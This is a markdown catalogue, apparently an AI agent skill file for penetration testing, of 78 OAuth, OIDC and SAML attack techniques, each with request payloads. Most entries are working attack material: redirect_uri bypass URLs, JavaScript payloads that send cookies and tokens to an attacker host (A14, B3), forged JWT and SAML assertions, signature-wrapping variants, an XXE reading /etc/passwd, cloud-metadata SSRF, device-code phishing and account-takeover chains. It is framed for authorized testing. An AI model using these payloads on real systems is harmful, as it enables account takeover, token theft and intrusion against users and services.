# OAuth / OIDC / SAML Technique Catalog (70+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
request/PoC and when to use it. Grouped §A–§G across OAuth, OIDC, and SAML. Foundation is
[PortSwigger OAuth](https://portswigger.net/web-security/oauth); advanced entries draw on
[RFC 9700](https://www.rfc-editor.org/rfc/rfc9700),
[HackTricks](https://book.hacktricks.xyz/pentesting-web/oauth-to-account-takeover),
SAML XSW research ([Somorovsky et al., *On Breaking SAML*](https://www.usenix.org/system/files/conference/usenixsecurity12/sec12-final91.pdf)),
and recent CVEs/writeups. Replace hosts with your collaborator and use your own test
accounts/IdP. JWT signature mechanics (`alg:none`, HS/RS confusion, `kid`/`jwk`/`jku`) live
in `../jwt`; this catalog references them. Legend: `‹…›` placeholder · `▸` technique ·
`⚑` gotcha · `★` high-signal.

> **Count check:** §A 14 · §B 8 · §C 5 · §D 11 · §E 15 · §F 17 · §G 8 = **78** distinct
> techniques. Pick by protocol + what the consumer fails to check (`SKILL.md` triage).

---

## §A — `redirect_uri` validation bypass (OAuth/OIDC)

Goal: deliver the victim's `code`/`token` to a URL you control. Send the victim a crafted
`/authorize` link while they have an AS session.

**▸ A1. No / arbitrary redirect validation.** AS accepts any host.
```
/authorize?client_id=‹C›&response_type=code&redirect_uri=https://‹YOUR-HOST›/cb&scope=openid
```

**▸ A2. Subdomain match.** Allowlist matches a suffix/prefix, or you own a subdomain (takeover).
```
redirect_uri=https://attacker.client.example/cb        (prefix of allowed host)
redirect_uri=https://client.example.‹YOUR-HOST›/cb      (suffix match flaw)
```

**▸ A3. Path append.** Host matched, path not. Append your path/open page.
```
redirect_uri=https://client.example/callback/../oauth-leak
redirect_uri=https://client.example/callback/‹open-page›
```

**▸ A4. Path traversal / normalization.** Climb out of the allowed path.
```
redirect_uri=https://client.example/callback/..%2f..%2f%40‹YOUR-HOST›
redirect_uri=https://client.example/cb/%2e%2e/%2e%2e/attacker
```

**▸ A5. Open redirect on the allowed host ★.** `redirect_uri` is exactly allowed, but that
host has an open redirect that forwards the `code`. Beats exact-match validation.
```
redirect_uri=https://client.example/login?returnTo=https://‹YOUR-HOST›
redirect_uri=https://client.example/out?url=//‹YOUR-HOST›      (code arrives, then bounces)
```
⚑ A 307/JS redirect preserves the query/fragment so the `code`/`token` rides along.

**▸ A6. `@` / userinfo host confusion.** Browser's real host is after `@`; a naive
validator reads before it.
```
redirect_uri=https://client.example@‹YOUR-HOST›/cb
redirect_uri=https://‹YOUR-HOST›%2f%2f@client.example/         (and reversed)
```

**▸ A7. Fragment / `#` smuggling.** Terminate the allowed value with `#`, append yours.
```
redirect_uri=https://‹YOUR-HOST›/cb#@client.example
redirect_uri=https://client.example/cb%23.‹YOUR-HOST›
```

**▸ A8. Regex anchor / unescaped-dot flaw.** Allowlist regex lacks `^`/`$` or escaping.
```
redirect_uri=https://client.example.‹YOUR-HOST›/      (missing $ anchor)
redirect_uri=https://clientXexample/                   (unescaped . matches any char)
redirect_uri=https://evil-client.example/              (missing ^ anchor)
```

**▸ A9. `localhost` / loopback.** Dev allowlists often keep loopback; some match it loosely.
```
redirect_uri=http://localhost:‹attacker-port›/cb
redirect_uri=http://127.0.0.1.‹YOUR-HOST›/             (loopback-looking suffix)
```

**▸ A10. Custom scheme / port confusion.** Mobile/desktop clients register `app://`; port
not part of match.
```
redirect_uri=com.target.app://cb       redirect_uri=https://client.example:‹other-port›/cb
```

**▸ A11. Encoding / parser differential.** Split the AS validator from the AS redirector.
```
redirect_uri=https://client.example%2f%2e%2e%2f%40‹YOUR-HOST›
redirect_uri=https://client.example%00.‹YOUR-HOST›      (null)   %E3%80%82 (ideographic dot)
double-encode: %252f %255c %2523
```

**▸ A12. Extra / duplicate `redirect_uri` (HPP).** AS validates one occurrence, redirects to
another.
```
?redirect_uri=https://client.example/cb&redirect_uri=https://‹YOUR-HOST›/cb
?redirect_uri=https://client.example/cb%26x=https://‹YOUR-HOST›
```

**▸ A13. Backslash / unicode host confusion.** `\` and unicode variants confuse URL parsers.
```
redirect_uri=https://client.example\@‹YOUR-HOST›/cb
redirect_uri=https:/\‹YOUR-HOST›        redirect_uri=https://‹YOUR-HOST›\.client.example
```

**▸ A14. Dangerous scheme in `redirect_uri`.** AS reflects it into a 302 → XSS/token-read.
```
redirect_uri=javascript:fetch('//‹YOUR-HOST›/?'+document.cookie)
redirect_uri=data:text/html,<script>top.location='//‹YOUR-HOST›/?'+location.hash</script>
```

---

## §B — Authorization-code & token theft / leakage

**▸ B1. `Referer` leakage of `code`/`state`.** The callback page loads a third-party
resource; the full URL (with `?code=`) leaks via `Referer`. Confirm with a page you host.

**▸ B2. Open redirect on the client callback ★.** The client's callback forwards to a
`returnTo`/`next` param after login → `code` (or session) leaks onward.
```
GET /callback?code=‹CODE›&state=‹S›&next=https://‹YOUR-HOST›
```

**▸ B3. `web_message` / `postMessage` weak `targetOrigin`.** Request
`response_mode=web_message`; if the AS posts the code with `targetOrigin='*'`, a framing page
reads it.
```
window.addEventListener('message',e=>fetch('//‹YOUR-HOST›/?'+encodeURIComponent(e.data)));
```

**▸ B4. History / proxy / log leak (implicit).** `access_token` in the fragment persists in
history and any logging proxy; combine with a shared machine or a log-read bug.

**▸ B5. Single-use code race.** Codes are one-time; redeem *your* captured code before the
victim's client does (or trigger a `prompt=none` re-issue). Turbo Intruder the token endpoint.

**▸ B6. Token-endpoint `redirect_uri` mismatch not enforced.** Redeem the code with a
different `redirect_uri` than `/authorize` used; if accepted, the delivery binding is broken.
```
POST /token  grant_type=authorization_code&code=‹CODE›&redirect_uri=https://‹YOUR-HOST›/cb
```

**▸ B7. Authorization-code injection.** Place *your own* valid code into the victim's
callback (no PKCE/`state` binding) so the victim's client logs them into **your** account
(forced linking) — or inject the victim's code into your session for ATO. See `06`.
```
https://client.example/callback?code=‹ATTACKER-CODE›&state=‹echoed›
```

**▸ B8. Access/`id_token` substitution (implicit/hybrid).** Replace the callback token with
one you minted for a *different* client/user; if the client skips `aud`/`azp`/`at_hash`
checks it accepts it (OIDC `04` E6/E15).

---

## §C — CSRF, `state` & session binding

**▸ C1. Missing `state` → login CSRF / forced linking ★.** No `state` at all → deliver a
callback carrying *your* code to the victim; their browser binds your identity. Chains to
forced account-linking ATO (`06`).

**▸ C2. Static / predictable `state`.** `state=1`, timestamp, or per-app constant → attacker
forges a valid-looking callback.

**▸ C3. `state` echoed but not verified.** The client reflects `state` but never compares it
to the session value. Test: replay a callback with a wrong `state`; if it logs in, unbound.

**▸ C4. `state` reuse / not single-use.** Same `state` accepted twice → replay the whole
callback.

**▸ C5. Cross-session code/callback replay.** Capture a full `?code=&state=` callback, replay
it in a *different* browser session; success = no browser/PKCE binding → injection viable.

---

## §D — Flow & parameter abuse

**▸ D1. Implicit token leak.** Force `response_type=token`; `access_token` lands in the
fragment with no exchange — read it via a `redirect_uri`/open-redirect to your `location.hash`.

**▸ D2. `response_mode` flip.** Move the artifact into a leakier channel.
```
?response_mode=fragment      ?response_mode=web_message      ?response_mode=form_post→query
```

**▸ D3. `response_type` upgrade to hybrid.** Add a front-channel token to a code flow to get
a substitutable `id_token`/`token`.
```
?response_type=code%20id_token%20token&nonce=‹N›
```

**▸ D4. `prompt=none` silent issuance ★.** If the victim has an AS session, the AS returns a
code/token with no UI → zero-interaction grab when paired with a `redirect_uri` leak.
```
/authorize?...&prompt=none&redirect_uri=‹§A bypass›
```

**▸ D5. Consent-screen bypass.** First-party/pre-authorized `client_id` skips consent; reuse
its trust with your `redirect_uri` bend, or downgrade `scope` below the consent threshold.

**▸ D6. Scope escalation.** Request more than the UI offers and see if it's granted/honored.
```
?scope=openid%20email%20offline_access%20admin%20read:all
```

**▸ D7. PKCE stripping / downgrade.** Remove `code_challenge`; if the token endpoint then
redeems without a `code_verifier`, PKCE protection is gone → code injection works again.

**▸ D8. PKCE `plain` method.** Force `code_challenge_method=plain` so `verifier==challenge`;
if you can read the challenge you hold the verifier.
```
?code_challenge=‹ATTACKER-VALUE›&code_challenge_method=plain
```

**▸ D9. Mix-up attack (`iss` confusion).** Client supports >1 AS; return AS-A's response as
if from AS-B so the client leaks/mis-redeems the code. Defense = `iss` param
([RFC 9700 §4.4](https://www.rfc-editor.org/rfc/rfc9700#name-mix-up-attacks)); test by
swapping which AS the callback claims to be from.

**▸ D10. Device-code phishing.** Start the device flow for a known `client_id`, phish the
victim to approve your `user_code`; poll to receive their tokens — survives MFA
([Okta](https://www.okta.com/blog/threat-intelligence/device-code-phishing--it-s-phishing-with-dynamite/)).
```
POST /devicecode  client_id=‹KNOWN›&scope=openid    → user_code shown to victim; you poll /token
```

**▸ D11. Refresh-token abuse.** No rotation/revocation → a captured refresh token mints
tokens indefinitely; test reuse after logout/password change.
```
POST /token  grant_type=refresh_token&refresh_token=‹RT›&client_id=‹C›
```

---

## §E — OpenID Connect: `id_token` validation, signature & SSRF

Full detail in `04`; JWT-signature mechanics in `../jwt`.

**▸ E1. `id_token` `alg:none`.** Strip the signature; if accepted, forge any `sub`/`email`
(→`../jwt`).
```
{"alg":"none"} . {"sub":"victim","email":"victim@‹target›","email_verified":true} .
```

**▸ E2. HS/RS algorithm confusion.** Re-sign an RS256 `id_token` as HS256 using the OP's
public key as the HMAC secret (→`../jwt`).

**▸ E3. Signature not verified at all.** Client decodes the `id_token` but never checks the
signature → arbitrary claims. Test with a garbage signature.

**▸ E4. Missing `nonce` → `id_token` replay.** Client sends no `nonce` or never checks it →
replay/inject an `id_token` captured elsewhere.

**▸ E5. `nonce` not bound / reused.** `nonce` present but not tied to the session, or accepted
twice → replay.

**▸ E6. `aud` not validated ★.** Client accepts an `id_token` whose `aud` is a *different*
client_id → use a token minted for another app (or your own client) to log in here.

**▸ E7. `iss` not validated.** Client accepts a token from the wrong issuer → mint one at
your own OP / a provider you control and present it.

**▸ E8. `azp` ignored (multi-audience).** Token with an array `aud` + wrong `azp` accepted →
cross-client impersonation.

**▸ E9. `jku` / `jwks_uri` SSRF + rogue key ★.** If the client/OP fetches signing keys from a
header/param URL, host your JWKS and forge tokens; also a blind-SSRF primitive.
```
header: {"alg":"RS256","jku":"https://‹YOUR-HOST›/jwks.json"}   → sign with your private key
```

**▸ E10. `kid` traversal / `jwk` header smuggling.** Point `kid` at a predictable file or
embed your own `jwk` in the header (→`../jwt`).
```
{"alg":"RS256","kid":"../../../../dev/null","jwk":{...attacker key...}}
```

**▸ E11. `request_uri` SSRF (JAR by reference).** OIDC request object fetched from a URL →
point it internally / at your payload.
```
/authorize?client_id=‹C›&request_uri=https://‹YOUR-HOST›/req.jwt     (or an internal URL)
```

**▸ E12. Unsigned / overridable `request` object.** Client accepts an unsigned `request` JWT,
or request params override validated ones → inject `redirect_uri`/`scope` inside the object.

**▸ E13. Dynamic client registration abuse.** `POST /register` with attacker URLs:
`redirect_uris` (poison), `jwks_uri`/`sector_identifier_uri`/`logo_uri` (SSRF).
```
POST /register {"redirect_uris":["https://‹YOUR-HOST›/cb"],"jwks_uri":"http://169.254.169.254/..."}
```

**▸ E14. Claim-source / `sub`-vs-`email` confusion.** Client keys the account on `email`
instead of `iss`+`sub`, or trusts `email` without `email_verified` → identity spoof (→`06`).

**▸ E15. `at_hash` / `c_hash` not validated (hybrid).** Front-channel `id_token` not bound to
the `access_token`/`code` it came with → substitute a mismatched token.

---

## §F — SAML

Full mechanics, flow, and XML templates in `05` and `08`. Goal: get the SP to accept an
assertion asserting a victim's identity.

**▸ F1. Signature exclusion / stripping ★.** Remove the `<ds:Signature>` element entirely; if
the SP accepts an unsigned assertion, you forge any `NameID`. First test every time.
```xml
<!-- delete <ds:Signature>...</ds:Signature>, edit <saml:NameID>admin@‹target›</saml:NameID> -->
```

**▸ F2. Unsigned-assertion acceptance.** SP checks only the *Response* signature (or a
wrapper) but consumes an **unsigned** inner assertion — sign nothing, inject the assertion.

**▸ F3. XSW1 — Response wrapping.** Keep the signed `<Response>`, add a **forged** `<Response>`
sibling with your identity; the signed one satisfies the verifier, the forged one is
processed. (Somorovsky XSW1.)

**▸ F4. XSW2 — detached signature.** XSW1 variant: the signature references the original by
`ID` but is moved so the processor reads the forged element. (XSW2.)

**▸ F5. XSW3 — forged assertion as preceding sibling.** Insert a forged `<Assertion>` as a
sibling *before* the signed one; signature validates on the original, SP reads the first/forged.
```xml
<Response><Assertion ID="forged">‹victim NameID, no sig›</Assertion>
          <Assertion ID="orig">‹original + valid Signature›</Assertion></Response>
```

**▸ F6. XSW4 — forged assertion contains the signed one.** The original signed assertion is
nested *inside* the forged assertion (as a child); processor reads the outer forged. (XSW4.)

**▸ F7. XSW5 — copied signature value.** The valid signature's referenced element is the
forged assertion while the original is tucked in `<Extensions>`/elsewhere. (XSW5.)

**▸ F8. XSW6 — signed assertion into `Object`.** Original signed assertion relocated into the
`<ds:Object>` of the signature inside the forged assertion. (XSW6.)

**▸ F9. XSW7 — `Extensions` wrapper.** Forged assertion placed in an `<Extensions>` block with
the schema loophole that lets it carry the valid signature's ID. (XSW7.)

**▸ F10. XSW8 — `Object` of original signature.** For schemas that reject XSW7: push the
original assertion into the `<ds:Object>` of the *original* signature, forged assertion read
as top-level. (XSW8.)
⚑ XSW works because validation and the identity-read traverse the DOM differently (ID
resolution vs XPath/first-match). Fire all 8 with SAML Raider; one usually lands (`09`).

**▸ F11. Signature / key confusion.** Re-sign with a **self-signed** cert you generated and
re-submit the SP's own cert / key reference; or HMAC the document using the IdP's public
cert as the secret; or downgrade the SignatureMethod. Works if the SP doesn't pin the IdP's
key/thumbprint.

**▸ F12. XML-comment (canonicalization) injection ★.** Insert a comment inside `<NameID>`;
canonicalization drops it before signature check (signature still valid) but the SP's text
extractor stops at the comment → reads a different user.
```xml
<saml:NameID>admin@‹target›<!---->.evil</saml:NameID>   → SP reads "admin@‹target›"
```
([SSOJet](https://ssojet.com/blog/saml-comment-injection-nameid), Duo/CVE-2018 class.)

**▸ F13. XXE in `SAMLResponse`.** The SP parses attacker XML → inject a DOCTYPE/entity for
file read or SSRF (→`../xxe`). Great when signatures aren't enforced pre-parse.
```xml
<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]> ... <saml:NameID>&e;</saml:NameID>
```

**▸ F14. Recipient / Destination / ACS not validated.** `SubjectConfirmationData@Recipient`
or `Response@Destination` not checked → replay an assertion captured at one SP against
another (assertion-reuse across SPs).

**▸ F15. Audience (`<AudienceRestriction>`) not validated.** SP ignores the intended audience
(its own entityID) → an assertion for SP-A accepted by SP-B.

**▸ F16. Time / `InResponseTo` / replay.** `NotBefore`/`NotOnOrAfter` not enforced (replay an
old assertion), or `InResponseTo` missing (IdP-initiated forgery / replay of a captured one),
or no assertion-ID replay cache (reuse the same assertion repeatedly).

**▸ F17. IdP-initiated abuse / parser differential / entityID spoof.** Where IdP-initiated SSO
is allowed, submit a crafted assertion unsolicited; spoof the `Issuer` entityID to an IdP the
SP over-trusts; or exploit a parser mismatch between the signature-check library and the
identity-read library. Recent class: ruby-saml **CVE-2024-45409** / **CVE-2025-25291**,
samlify **CVE-2025-47949**, node-saml **CVE-2025-54369**, GitHub Enterprise
**CVE-2025-23369** (libxml2 caching) — see
[PortSwigger "The Fragile Lock"](https://portswigger.net/research/the-fragile-lock).

---

## §G — Account-takeover / identity-mapping chains

Full walk-throughs in `06`. These turn a token/assertion flaw into a victim account.

**▸ G1. Unverified-email account linking ★.** RP links a provider identity to a local account
by email without checking `email_verified`. Use a provider (or your own IdP) that returns an
unverified `email=victim@‹target›` → log into the victim's account.

**▸ G2. Pre-account-takeover.** Register locally with `victim@‹target›` before the victim;
when they later "Sign in with Google", the RP links the verified provider identity to *your*
pre-existing record (or vice-versa) → shared/attacker-controlled account.

**▸ G3. Forced linking to attacker (OAuth login CSRF).** Missing `state` on the *link*
endpoint → deliver a callback with your provider code to the victim; their account links
*your* identity, letting you log in as them later (or they into yours).

**▸ G4. `redirect_uri` code theft → ATO.** §A/§B leak the victim's code → redeem → full
session → change email/password/2FA. The canonical end-to-end chain (`07`).

**▸ G5. Email-collision / normalization.** `Victim@x`, `victim@x`, `victim+a@x`, unicode
homoglyph, or trailing-dot Gmail tricks collide with the victim after the RP normalizes →
account merge.

**▸ G6. Provider confusion.** Same email at two IdPs; RP trusts whichever asserts it →
register the email at an IdP you control / a weaker IdP and log into the victim's account.

**▸ G7. Link endpoint CSRF / no re-auth.** `/connect/‹provider›` performs linking with no
CSRF token and no password re-prompt → force-link the attacker's identity.

**▸ G8. 2FA / step-up bypass via OAuth path.** The local login enforces 2FA but the
"Sign in with ‹provider›" path doesn't → bypass 2FA entirely once an identity is linked
([Sallam Discord writeup](https://sallam.gitbook.io/sec-88/write-ups/discord-oauth-misconfig-ato-pre-ato-and-2fa-bypass)).

---

## Choosing fast

- Can you control delivery? → §A (`redirect_uri`) + §B (leak) + §D1–D4.
- Is `state`/`nonce` missing or unbound? → §C, then forced-linking §G3.
- OIDC token in play? → §E (signature/claim) + `04` + `../jwt`.
- SAML POST to an ACS? → §F: F1 (exclusion) → F12 (comment) → F3-F10 (XSW) → F11 (key).
- Want the account, not just the token? → §G and `06`.
- Any URL the server fetches (`jku`/`request_uri`/metadata/registration)? → SSRF (E9/E11/E13).
